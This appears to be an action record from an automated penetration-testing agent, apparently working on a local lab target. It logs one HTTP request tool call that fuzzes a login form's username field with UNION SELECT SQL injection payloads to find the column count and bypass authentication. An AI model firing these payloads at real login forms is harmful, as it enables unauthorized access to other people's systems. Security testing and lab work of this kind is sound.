# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"username={{params(u)}}\u0026password=zzz\u0026submit=submit","concurrent":4,"content-type":"application/x-www-form-urlencoded","fuzztag":true,"keyword":"Success","max-body-size":512,"max-requests":10,"method":"POST","redirect-times":0,"url":"http://127.0.0.1:32827/index.php","variables":{"u":["xxx' UNION SELECT 'zzz'-- -","xxx' UNION SELECT 'zzz','zzz'-- -","xxx' UNION SELECT 'zzz','zzz','zzz'-- -","xxx' UNION SELECT 'zzz','zzz','zzz','zzz'-- -","xxx' UNION SELECT 'zzz','zzz','zzz','zzz','zzz'-- -","xxx' UNION SELECT 'zzz','zzz','zzz','zzz','zzz','zzz'-- -","xxx' UNION SELECT 'zzz','zzz','zzz','zzz','zzz','zzz','zzz'-- -","xxx' UNION SELECT 'zzz','zzz','zzz','zzz','zzz','zzz','zzz','zzz'-- -"]}},"identifier":"sqli_union_ghost_colcount"}
```

